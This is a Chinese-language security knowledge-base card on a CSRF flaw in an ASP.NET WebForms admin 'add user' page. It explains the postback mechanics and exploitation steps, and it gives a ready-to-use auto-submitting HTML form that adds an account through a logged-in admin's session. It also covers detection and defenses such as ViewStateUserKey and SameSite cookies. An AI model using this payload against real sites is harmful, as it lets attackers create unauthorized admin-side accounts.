---
id: web-generic-csrf-aspnet-webforms-admin-user-add-no-token
title: ASP.NET WebForms 后台添加用户页无 CSRF Token：跨站表单带 __EVENTTARGET/__VIEWSTATE/__VIEWSTATEGENERATOR 回发触发 add_Click，借管理员会话添加账号
type: scenario
domain: web
path: web/generic/csrf
technique: aspnet-webforms-admin-adduser-csrf
tags:
- web
- csrf
- aspnet
- webforms
- viewstate
- admin
- no-token
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1470
  verified_at: '2026-12-21T13:28:53+08:00'
  notes: 已对照原文及 img13-15 核对：add_Click→UsersHelper.AddUser 重载（displayname 默认 username、avatar 默认 images/avtor.jpg、Pinyin.GetFirst、Helper.Encrypt 后参数化 not exists 插入）与「无 csrf 验证」结论一致，原文 CSRF PoC 表字段（__EVENTTARGET/__EVENTARGUMENT/__VIEWSTATE 空、__VIEWSTATEGENERATOR=E0800D22、username/password 等）与卡一致（action 域名已占位、add 乱码值已说明）；dedup 仅 self-duplicate，同 sink 相关卡均为 PHP CMS，--force 按 append_scenario 差异（WebForms 回发字段与环境）保留成立；原文未给受影响版本，未设 affected_versions。
url: /docs/web/generic/csrf/web-generic-csrf-aspnet-webforms-admin-user-add-no-token/
draft: false
kb_aliases:
- ASP.NET WebForms CSRF
- aspx 后台添加用户 CSRF
- __VIEWSTATEGENERATOR CSRF
- WebForms 无 CSRF Token
- 后台 AddUser CSRF
---

## 一句话结论

ASP.NET WebForms 后台的管理员「添加用户」页（`/admin/Users_EditUser.aspx`）在 `add_Click → UsersHelper.AddUser(...)` 全流程没有任何 CSRF Token、Referer 校验或 ViewStateUserKey/AntiForgery 机制；攻击者构造一个跨站自动提交表单，带上 WebForms 回发所需的 `__EVENTTARGET`、`__EVENTARGUMENT`（空）、`__VIEWSTATE`（可留空）、`__VIEWSTATEGENERATOR` 以及 username/password 等字段 POST 到该页，即可借已登录管理员的会话在其站点新增用户。

## 原理

- **WebForms 回发字段**：ASP.NET WebForms 的按钮事件依赖表单里的隐藏字段 `__EVENTTARGET`/`__EVENTARGUMENT`/`__VIEWSTATE`/`__VIEWSTATEGENERATOR` 来判定是否回发及事件来源；页面未启用 ViewState MAC 校验（或未设置 ViewStateUserKey）时 `__VIEWSTATE` 可以为空，跨站表单照样触发 `IsPostBack` 与 `add_Click`。
- **服务端处理链**：`add_Click` 调 `UsersHelper.AddUser(this.username.Text, this.password.Text, this.displayname.Text, this.office.Text, this.fax.Text, this.tel.Text, this.email.Text, this.department.Text, ...)`，内部先 `if(displayname=="") displayname=username`、补默认头像 `images/avtor.jpg`、拼音 `Pinyin.GetFirst(displayname)`，再调重载 `AddUser(...)`：`password = Helper.Encrypt(password)` 后用参数化 SQL `if(not exists(select * from users_users where username=@username)) begin insert into users_users(...) values(@username,...)` 插入——参数化防住了 SQL 注入，但**没有 CSRF 校验**。
- **为什么成立**：后台页面仅凭 Forms 认证 Cookie（ASPXAUTH）鉴权；跨站表单提交时浏览器自动带上该 Cookie（当时浏览器未默认 SameSite=Lax/Strict），服务端无法区分是否管理员本人在页面上操作，于是按正常业务新增用户。
- 该站点的其它防御（登录用预编译、Front 端有 XSS/SQLi 防护）都挡不住这种「无 Token 的状态变更」。

## 触发条件

- 存在后台添加用户/编辑用户接口，且只靠 Cookie/Session 鉴权，响应中无 AntiForgeryToken，服务端不校验 Token/Origin/Referer；
- WebForms 页面允许空 `__VIEWSTATE` 提交（未强制 ViewState MAC / ViewStateUserKey）；
- 攻击者能诱使已登录的管理员打开恶意页面；
- ASPXAUTH Cookie 随跨站 POST 发送（未设 SameSite=Strict 等）。

## 利用步骤

1. 以管理员会话抓取「添加用户」页的 POST 请求，记录 `__VIEWSTATEGENERATOR` 值及所有表单字段名（username、password、image_small、image_big、email、department、displayname、tel、office、title、mobile、staffcode、sex、fax、intro、add 等）。
2. 构造自动提交的跨站 HTML 表单（可用 Burp 的 CSRF PoC 生成器），`__EVENTTARGET`/`__EVENTARGUMENT`/`__VIEWSTATE` 留空，填好目标账号密码。
3. 把页面托管到攻击者站点，诱导已登录管理员访问（或配合其他自提交技巧）。
4. 管理员浏览器带 ASPXAUTH 提交 → `add_Click` → `AddUser` 插入新用户；随后用新账号登录验证。

## PoC

```html
<html>
  <!-- CSRF PoC -->
  <body>
  <script>history.pushState('', '', '/')</script>
    <form action="http://target.example/admin/Users_EditUser.aspx" method="POST">
      <input type="hidden" name="__EVENTTARGET" value="" />
      <input type="hidden" name="__EVENTARGUMENT" value="" />
      <input type="hidden" name="__VIEWSTATE" value="" />
      <input type="hidden" name="__VIEWSTATEGENERATOR" value="E0800D22" />
      <input type="hidden" name="username" value="usertest" />
      <input type="hidden" name="password" value="123456" />
      <input type="hidden" name="image_small" value="" />
      <input type="hidden" name="image_big" value="" />
      <input type="hidden" name="email" value="" />
      <input type="hidden" name="department" value="" />
      <input type="hidden" name="displayname" value="" />
      <input type="hidden" name="tel" value="" />
      <input type="hidden" name="office" value="" />
      <input type="hidden" name="title" value="" />
      <input type="hidden" name="mobile" value="" />
      <input type="hidden" name="staffcode" value="" />
      <input type="hidden" name="sex" value="" />
      <input type="hidden" name="fax" value="" />
      <input type="hidden" name="intro" value="" />
      <input type="hidden" name="add" value="添加" />
      <input type="submit" value="Submit request" />
    </form>
  </body>
</html>
```

说明：`__VIEWSTATEGENERATOR` 取抓包得到的页面值（原文为 `E0800D22`）；`target.example` 为占位，原文 PoC 中 `add` 字段值为乱码（编码问题），需按目标页面实际编码填写按钮文本。

## 变体与关联

- 关联 `[[web-generic-csrf-missing-token-state-changing-endpoint]]`：状态变更接口无 CSRF Token 的通用卡（本卡是其 ASP.NET WebForms 后台添加用户的具体形态与回发字段要点）。
- 关联 `[[web-generic-csrf-pbcms-admin-user-add-no-token]]`：另一产品的后台新增用户无 Token CSRF。
- 关联 `[[web-dotnet-deser-viewstate-userkey-masterpage-bypass]]`：ASP.NET ViewStateUserKey/Anti-XSRF 防护被绕过（有防护时的对立面）。
- 变体：若后台页面启用了 AntiForgeryToken（ASP.NET MVC `@Html.AntiForgeryToken()`）或 ViewStateUserKey，需另找无防护页面或绕过；用户编辑/删除等其它后台操作同样可能无 Token。
- 边界：Cookie 设了 SameSite=Strict/Lax（Lax 下跨站 POST 不发送）或服务端校验 Origin/Referer 时失效。

## 检测与防御

- 检测：后台 POST 缺少 AntiForgeryToken 字段；Access/应用日志中带 `__VIEWSTATE` 的跨站来源 POST；异常 Referer。
- 防御：ASP.NET WebForms 启用 `ViewStateUserKey`（按用户/会话绑定）或加 AntiForgeryToken 校验；校验 Origin/Referer；Cookie 设 SameSite=Lax/Strict；后台敏感操作加二次确认/重认证。
